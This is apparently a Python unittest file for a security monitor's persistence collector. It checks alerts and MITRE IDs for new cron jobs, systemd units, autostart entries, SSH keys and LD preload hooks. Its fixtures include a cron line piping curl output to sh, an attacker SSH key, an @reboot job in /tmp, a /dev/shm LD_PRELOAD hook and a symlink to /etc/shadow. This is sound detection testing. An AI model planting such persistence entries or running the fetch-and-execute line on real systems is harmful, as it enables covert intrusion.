"""Tests for collectors.persistence + the 'persistence' rule. Temp DB and temp directories only; no root, no network.
Run: .venv/bin/python tests/test_persistence.py"""
import os, sys, tempfile, unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
from core import db  # noqa: E402

_TMP = tempfile.mkdtemp(prefix="soc-test-persist-")
db.DB_PATH = os.path.join(_TMP, "test.db")
db.init()
from collectors import persistence as P  # noqa: E402
from detectors import rules  # noqa: E402

W = os.path.join(_TMP, "w")
for d in ("cron.d", "systemd", "autostart", "locked"): os.makedirs(os.path.join(W, d))
P.DIRS = [("cron", os.path.join(W, "cron.d"), False), ("systemd", os.path.join(W, "systemd"), True),
          ("autostart", os.path.join(W, "autostart"), False), ("cron", os.path.join(W, "locked"), False)]
P.FILES = [("shell", os.path.join(W, ".bashrc")), ("ssh_keys", os.path.join(W, "authorized_keys")),
           ("preload", os.path.join(W, "ld.so.preload"))]
CRON = {"text": ""}
ENV = {}
PKG = {"recent": False, "owned": False}
P._crontab = lambda: CRON["text"]
P._env_scan = lambda: dict(ENV)
P._dpkg_recent = lambda: PKG["recent"]
P._dpkg_owned = lambda path: PKG["owned"]


def write(rel, text):
    p = os.path.join(W, rel)
    with open(p, "w") as f: f.write(text)
    st = os.stat(p); os.utime(p, ns=(st.st_atime_ns, st.st_mtime_ns + 1_000_000))   # force a new mtime
    return p


def scan():
    P._check_once(False)
    evs = [db._row(r) for r in db.conn().execute("SELECT * FROM events WHERE source='persistence' AND id>? ORDER BY id",
                                                  (scan.last,))]
    if evs: scan.last = evs[-1]["id"]
    for e in evs: rules.process(e)
    return evs
scan.last = 0


def alerts():
    return [db._row(r) for r in db.conn().execute("SELECT * FROM alerts WHERE rule='persistence' ORDER BY id")]


class Persistence(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        write(".bashrc", "alias ll='ls -l'\n")
        write("cron.d/existing", "0 3 * * * root /usr/bin/true\n")
        P._check_once(True)                                          # silent baseline

    def setUp(self):
        db.conn().execute("DELETE FROM alerts"); db.conn().commit()

    def test_01_baseline_silent_and_unchanged_quiet(self):
        self.assertEqual(scan(), [])
        self.assertEqual(alerts(), [])

    def test_02_new_cron_file(self):
        write("cron.d/job", "*/5 * * * * alice /usr/bin/backup\n")
        evs = scan()
        self.assertEqual([e["kind"] for e in evs], ["persist_added"])
        a = alerts(); self.assertEqual(len(a), 1)
        self.assertEqual(a[0]["severity"], 2)
        self.assertEqual(a[0]["data"]["mitre"], "T1053.003")

    def test_03_suspicious_content_raises_severity(self):
        write("cron.d/evil", "* * * * * alice curl http://x | sh\n")
        scan(); a = alerts()
        self.assertEqual(a[0]["severity"], 3)
        self.assertIn("curl", a[0]["data"]["evidence"]["suspicious"])

    def test_04_shell_rc_low(self):
        write(".bashrc", "alias ll='ls -l'\nexport EDITOR=vim\n")
        scan(); a = alerts()
        self.assertEqual((a[0]["severity"], a[0]["data"]["mitre"]), (1, "T1546.004"))

    def test_05_touch_without_content_change_is_quiet(self):
        p = os.path.join(W, ".bashrc"); st = os.stat(p)
        os.utime(p, ns=(st.st_atime_ns, st.st_mtime_ns + 5_000_000))
        self.assertEqual(scan(), [])

    def test_06_authorized_keys_high(self):
        write("authorized_keys", "ssh-ed25519 AAAAC3Nza attacker@x\n")
        scan(); a = alerts()
        self.assertEqual((a[0]["severity"], a[0]["data"]["mitre"]), (3, "T1098.004"))

    def test_07_ld_so_preload_never_package_noise(self):
        PKG.update(recent=True, owned=True)
        try:
            write("ld.so.preload", "/tmp/libx.so\n")
            scan(); a = alerts()                                        # dpkg activity must not downgrade it
            self.assertEqual((a[0]["severity"], a[0]["data"]["mitre"]), (4, "T1574.006"))
        finally:
            PKG.update(recent=False, owned=False)

    def test_08_package_update_is_info(self):
        PKG.update(recent=True, owned=True)
        try:
            write("systemd/foo.service", "[Service]\nExecStart=/usr/bin/foo\n")
            scan(); a = alerts()
            self.assertEqual(a[0]["severity"], 0)
            self.assertTrue(a[0]["data"]["evidence"]["package_update"])
        finally:
            PKG.update(recent=False, owned=False)

    def test_09_systemd_symlink_and_autostart(self):
        os.makedirs(os.path.join(W, "systemd", "default.target.wants"), exist_ok=True)
        os.symlink("/dev/shm/x.service", os.path.join(W, "systemd", "default.target.wants", "x.service"))
        write("autostart/updater.desktop", "[Desktop Entry]\nExec=/home/alice/.local/bin/upd\n")
        scan(); a = {x["data"]["evidence"]["category"]: x for x in alerts()}
        self.assertEqual(a["systemd"]["severity"], 3)               # link into /dev/shm is suspicious
        self.assertEqual(a["autostart"]["data"]["mitre"], "T1547.013")

    def test_10_removal_event_but_no_alert(self):
        os.remove(os.path.join(W, "cron.d", "job"))
        evs = scan()
        self.assertIn("persist_removed", [e["kind"] for e in evs])
        self.assertEqual(alerts(), [])

    def test_11_user_crontab(self):
        CRON["text"] = "@reboot /tmp/.x\n"
        scan(); a = alerts()
        self.assertEqual((a[0]["severity"], a[0]["data"]["mitre"]), (3, "T1053.003"))
        P._crontab = lambda: None                                   # crontab -l failing is not a removal
        try: self.assertEqual(scan(), [])
        finally: P._crontab = lambda: CRON["text"]

    def test_12_ld_preload_env(self):
        ENV[("/usr/bin/bash", "LD_PRELOAD", "/dev/shm/hook.so")] = (4242, "bash")
        scan(); a = alerts()
        self.assertEqual((a[0]["severity"], a[0]["data"]["mitre"]), (4, "T1574.006"))
        self.assertEqual(scan(), [])                                # same env seen again: quiet

    def test_13_unreadable_dir_watched_by_mtime(self):
        locked = os.path.join(W, "locked")
        orig = os.access
        P.os.access = lambda p, m: False if p == locked else orig(p, m)
        try:
            P._items.pop(locked + "/", None); P._check_once(True)   # re-baseline as unreadable
            st = os.stat(locked); os.utime(locked, ns=(st.st_atime_ns, st.st_mtime_ns + 9_000_000))
            evs = scan()
            self.assertEqual([e["kind"] for e in evs if e["kind"] == "persist_dir_changed"], ["persist_dir_changed"])
        finally:
            P.os.access = orig
            P._check_once(True)                                         # readable again: re-baseline silently

    def test_14_baseline_roundtrip(self):
        P._state["baseline_ts"] = 1.0; P._save()
        saved = dict(P._items); P._items.clear(); P._env_seen.clear()
        self.assertTrue(P._load())
        self.assertEqual(set(P._items), set(saved))
        self.assertEqual(scan(), [])

    def test_15_symlink_file_not_followed(self):
        os.symlink("/etc/shadow", os.path.join(W, "cron.d", "link"))
        evs = scan()
        e = [x for x in evs if x["data"]["path"].endswith("/link")][0]
        self.assertEqual(e["data"]["link_target"], "/etc/shadow")
        self.assertNotIn("snippet", e["data"])


if __name__ == "__main__":
    unittest.main(verbosity=1)
